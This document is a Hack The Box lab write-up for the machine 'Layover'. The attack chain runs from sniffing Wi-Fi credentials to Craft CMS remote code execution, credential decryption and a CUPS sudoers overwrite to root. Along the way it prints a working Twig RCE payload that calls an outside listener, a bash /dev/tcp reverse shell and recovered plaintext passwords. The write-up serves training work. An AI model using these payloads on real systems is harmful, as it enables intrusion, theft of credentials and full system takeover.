# HTB Layover — Full Writeup

## Overview

Layover was a multi-stage Linux machine that combined wireless traffic analysis, Craft CMS exploitation, application credential recovery, and a local CUPS privilege-escalation vulnerability.

The full attack chain was:

```text
Airside workstation
        │
        ├── Monitor open airport Wi-Fi
        │
        └── Capture plaintext HTTP credentials
                    │
                    ▼
            jenny / Fl1ghtDeck2026!
                    │
                    ▼
          Craft CMS Solo 5.9.8
                    │
                    ├── Authenticated CP access
                    └── CVE-2026-31857
                              │
                              ▼
                         www-data
                              │
                    Read Craft .env + DB
                              │
                    htbairways_settings
                              │
                 decryptByKey(security key)
                              │
                              ▼
                 aporter / Skyp0rt_Relay!26
                              │
                              ▼
                    CUPS 2.4.16
                 CVE-2026-34990
                              │
                              ▼
                            root
```

---

## 1. Initial Access — Airside Workstation

The starting host had two wireless interfaces:

```bash
iw dev
nmcli -f DEVICE,TYPE,STATE,CONNECTION device status
nmcli device wifi list
```

The important result was:

```text
wlan2  connected     HTB International WiFi
wlan3  disconnected
```

`wlan2` was already associated with:

```text
HTB International WiFi
Channel 6
```

The second interface could therefore be dedicated to passive monitoring.

---

## 2. Put `wlan3` into Monitor Mode

Initially, capturing on `wlan3` produced zero packets because it was still a managed interface.

I changed it to monitor mode:

```bash
nmcli dev disconnect wlan3 2>/dev/null || true
nmcli device set wlan3 managed no

ip link set wlan3 down
iw dev wlan3 set type monitor
ip link set wlan3 up

iw dev wlan3 set channel 6
```

Verification:

```bash
iw dev wlan3 info
```

Result:

```text
Interface wlan3
    type monitor
    channel 6 (2437 MHz)
```

A quick capture confirmed raw 802.11 traffic:

```bash
timeout 10 tcpdump -i wlan3 -nn -e -c 20
```

The important indicator was:

```text
link-type IEEE802_11_RADIO
```

---

## 3. Capture Airport Wi-Fi Traffic

I captured traffic on channel 6:

```bash
tcpdump \
  -i wlan3 \
  -nn \
  -s0 \
  -w channel6.pcap
```

The resulting capture contained HTTP traffic:

```bash
tshark -r channel6.pcap -q -z io,phs
```

Relevant protocol hierarchy:

```text
http
  urlencoded-form
```

I listed HTTP requests:

```bash
tshark -r channel6.pcap \
  -Y 'http.request' \
  -T fields \
  -E separator='|' \
  -e frame.number \
  -e wlan.sa \
  -e wlan.da \
  -e ip.src \
  -e ip.dst \
  -e http.request.method \
  -e http.host \
  -e http.request.uri
```

This revealed repeated requests to:

```text
POST portal.international.htb/miles/login.php
```

The POST form data could be extracted directly:

```bash
tshark -r channel6.pcap \
  -Y 'http.request.method == "POST"' \
  -T fields \
  -E separator='|' \
  -E occurrence=a \
  -e frame.number \
  -e ip.src \
  -e ip.dst \
  -e http.host \
  -e http.request.uri \
  -e urlencoded-form.key \
  -e urlencoded-form.value
```

This exposed plaintext credentials five times:

```text
username,password | jenny,Fl1ghtDeck2026!
```

Credentials recovered:

```text
Username: jenny
Password: Fl1ghtDeck2026!
```

---

## 4. Craft CMS Credential Reuse

The portal at:

```text
http://portal.international.htb/admin
```

was running Craft CMS.

The Wi-Fi credential was reused successfully for the Craft control panel.

One important detail was that Craft expected the field:

```text
loginName
```

rather than `username`.

A clean curl login flow was:

```bash
TARGET='http://portal.international.htb'
USER='jenny'
PASS='Fl1ghtDeck2026!'

curl -sS \
  -c /tmp/craft.jar \
  "$TARGET/admin/login" \
  -o /tmp/login.html

CSRF=$(
  grep -oP 'name="CRAFT_CSRF_TOKEN" value="\K[^"]+' \
  /tmp/login.html |
  head -1
)
```

Then authenticate:

```bash
curl -sS \
  -b /tmp/craft.jar \
  -c /tmp/craft.jar \
  -H 'Accept: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "X-CSRF-Token: $CSRF" \
  -X POST \
  "$TARGET/index.php?p=admin/actions/users/login" \
  --data-urlencode "CRAFT_CSRF_TOKEN=$CSRF" \
  --data-urlencode "loginName=$USER" \
  --data-urlencode "password=$PASS" \
  --data-urlencode "rememberMe=1"
```

Session verification:

```bash
curl -sS \
  -b /tmp/craft.jar \
  -H 'Accept: application/json' \
  "$TARGET/index.php?p=admin/actions/users/session-info"
```

Result:

```json
{
    "isGuest": false,
    "id": 2,
    "username": "jenny",
    "email": "jenny.crawford@htb-international.htb"
}
```

The Craft dashboard additionally showed that `jenny` was a normal non-administrator account.

---

## 5. Craft Version Identification

Once authenticated, the control panel exposed the application information directly:

```text
PHP version              8.3.6
OS version               Linux 6.8.0-142-generic
Database                 MariaDB 10.11.14
Craft edition & version  Craft Solo 5.9.8
Yii version              2.0.54
Twig version             3.21.1
Guzzle version           7.14.2
```

The custom application module was also visible:

```text
htbairways    modules\htbairways\Module
```

This eliminated the need to infer the Craft version from static assets.

---

## 6. Craft CMS Authenticated RCE

I initially investigated CVE-2026-44011.

The authenticated request reached the vulnerable endpoint but returned:

```text
HTTP/1.1 500 Internal Server Error

{"name":"Exception","message":"A server error occurred.","code":0}
```

Rather than repeatedly modifying that payload, I pivoted to a vulnerability that matched this exact version particularly well:

```text
CVE-2026-31857
```

Craft CMS `5.9.8` was the final vulnerable release before the fix in `5.9.9`.

The vulnerability involved attacker-controlled `elementIds` being rendered through Twig in an unsafe context.

A callback payload was built using a `RelatedToConditionRule`:

```python
import json

twig = (
    "{{ ['curl -s http://10.13.37.182:8001/$(id|base64 -w0)']"
    "|map('system')|join }}"
)

payload = {
    "elementType": "craft\\elements\\Category",
    "siteId": 1,
    "search": "",
    "condition": {
        "class": "craft\\elements\\conditions\\ElementCondition",
        "elementType": "craft\\elements\\Category",
        "conditionRules": [
            {
                "class": "craft\\elements\\conditions\\RelatedToConditionRule",
                "elementType": "craft\\elements\\Entry",
                "elementIds": twig
            }
        ]
    }
}

print(json.dumps(payload))
```

The exploit was sent to:

```text
/admin/actions/element-search/search
```

with the authenticated cookies and CSRF token.

Listener:

```bash
nc -lvnp 8001
```

Successful callback:

```text
Connection received on 10.13.37.10

GET /dWlkPTMzKHd3dy1kYXRhKSBnaWQ9MzMod3d3LWRhdGEpIGdyb3Vwcz0zMyh3d3ctZGF0YSkK
```

Decoding the Base64 value showed:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmed.

---

## 7. Reverse Shell

I changed the Twig command to:

```bash
bash -c 'bash -i >& /dev/tcp/10.13.37.182/4444 0>&1'
```

Listener:

```bash
nc -lvnp 4444
```

Result:

```text
www-data@portal:~/portal/web$
```

Verification:

```bash
id
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The shell could be upgraded with:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

---

## 8. Application Enumeration

The Craft installation lived at:

```text
/var/www/portal
```

The `.env` file contained:

```text
CRAFT_SECURITY_KEY=IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr

CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=CraftDB_pw_2026
```

The custom module consisted of:

```text
modules/htbairways/Module.php
modules/htbairways/console/controllers/MilesController.php
```

Searching it:

```bash
grep -RniE \
'password|relay|smtp|encrypt|decrypt|credential' \
modules/htbairways
```

revealed that the application read SMTP relay settings from `htbairways_settings`.

More importantly, its own source documented that `mailRelayPassword` was Base64-decoded and decrypted using Craft's site security key.

---

## 9. Dump the HTB Airways Settings

Database access:

```bash
mysql \
  -u craftuser \
  -p'CraftDB_pw_2026' \
  craft
```

Query:

```sql
SELECT * FROM htbairways_settings;
```

Relevant values:

```text
mailRelayHost      mail.htbairways.htb
mailRelayPort      587
mailRelayUser      aporter
mailRelayPassword  <encrypted blob>
```

---

## 10. Decrypt `aporter`'s Password

The module performed effectively:

```php
Craft::$app->getSecurity()
    ->decryptByKey(
        base64_decode($kv['mailRelayPassword']),
        $securityKey
    );
```

I reproduced this using Yii.

```php
<?php

require '/var/www/portal/vendor/autoload.php';
require '/var/www/portal/vendor/yiisoft/yii2/Yii.php';

Yii::$container = new yii\di\Container();

$dotenv = Dotenv\Dotenv::createImmutable('/var/www/portal');
$dotenv->load();

$security = new yii\base\Security();

$encrypted = 'ENCRYPTED_VALUE_FROM_DATABASE';

$key = $_ENV['CRAFT_SECURITY_KEY'];

$pass = $security->decryptByKey(
    base64_decode($encrypted),
    $key
);

echo "Pass: " . $pass . PHP_EOL;
```

Running the decryptor returned:

```text
Pass: Skyp0rt_Relay!26
```

Credentials:

```text
aporter : Skyp0rt_Relay!26
```

---

## 11. Pivot to `aporter`

From the `www-data` shell:

```bash
su - aporter
```

Password:

```text
Skyp0rt_Relay!26
```

Result:

```bash
id
```

```text
uid=1001(aporter) gid=1001(aporter) groups=1001(aporter)
```

At this stage the user account was compromised.

---

## 12. Privilege Escalation Enumeration

`aporter` had no sudo permissions:

```bash
sudo -l
```

Result:

```text
Sorry, user aporter may not run sudo on portal.
```

However, CUPS immediately stood out:

```bash
cups-config --version
```

```text
2.4.16
```

The CUPS scheduler was running:

```bash
lpstat -r
```

```text
scheduler is running
```

The UNIX socket permissions were:

```bash
ls -la /run/cups/cups.sock
```

```text
srwxrwxrwx 1 root root ... /run/cups/cups.sock
```

And `cupsd` itself ran as root:

```bash
ps aux | grep '[c]upsd'
```

```text
root ... /usr/sbin/cupsd -f
```

This matched:

```text
CVE-2026-34990
```

in CUPS 2.4.16.

---

## 13. CUPS Local Root — CVE-2026-34990

The vulnerability allowed an unprivileged local user to obtain a reusable CUPS `Local` authorization token and exploit printer configuration handling to preserve a malicious:

```text
file:///...
```

destination.

Printing to that queue caused `cupsd`, running as root, to overwrite the chosen file.

The exploit targeted:

```text
/etc/sudoers.d/
```

with a line equivalent to:

```text
aporter ALL=(ALL) NOPASSWD: ALL
```

The PoC first created a fake local IPP service and caused CUPS to authenticate to it.

Successful token capture:

```text
[+] captured Local token:
855E61F9F51C71F30C321A89EF5CFC66
```

The exploit then started the `file://` persistence race:

```text
[*] attempt 1/12
[*] queue  : sudo184017275
[*] target : /etc/sudoers.d/aporterpwn117275
```

It succeeded on the first attempt:

```text
[+] ROOT achieved
[+] sudoers: /etc/sudoers.d/aporterpwn117275
```

Verification:

```bash
sudo -n /bin/bash
id
```

Result:

```text
uid=0(root) gid=0(root) groups=0(root)
```

---

## 14. Root Flag

```bash
cd /root
cat root.txt
```

Result:

```text
[REDACTED]
```

Machine rooted.

---

## Key Lessons

The most important lesson on this machine was not to remain stuck on one vulnerability. The first Craft authenticated RCE path produced an opaque HTTP 500, but all of the surrounding prerequisites were already confirmed. Instead of endlessly modifying that payload, checking the exact Craft release exposed CVE-2026-31857, which provided a much cleaner exploitation route.

The wireless stage also demonstrated why interface state matters. Capturing from a disconnected managed interface initially produced zero packets. Once `wlan3` was explicitly moved into monitor mode and locked to channel 6, the plaintext login traffic became immediately visible.

The application pivot was particularly clean because the developers effectively documented the credential-storage design in the custom module itself. Once `/var/www/portal/.env`, the database, and `MilesController.php` were available, there was no need for cracking: the intended decryption routine could simply be reproduced.

Finally, privilege-escalation enumeration was targeted rather than exhaustive. `sudo` was unavailable, the SUID list was ordinary, but a root-owned CUPS 2.4.16 daemon with a world-accessible local socket provided a direct match for a known local privilege-escalation primitive.

---

## Final Attack Chain

```text
Monitor HTB International WiFi
        ↓
Capture plaintext /miles/login.php POST
        ↓
jenny : Fl1ghtDeck2026!
        ↓
Craft Solo 5.9.8 control-panel access
        ↓
CVE-2026-31857
        ↓
www-data
        ↓
/var/www/portal/.env
        ↓
craftuser : CraftDB_pw_2026
        ↓
htbairways_settings
        ↓
Craft/Yii decryptByKey()
        ↓
aporter : Skyp0rt_Relay!26
        ↓
CUPS 2.4.16
        ↓
CVE-2026-34990
        ↓
sudoers overwrite
        ↓
root
```
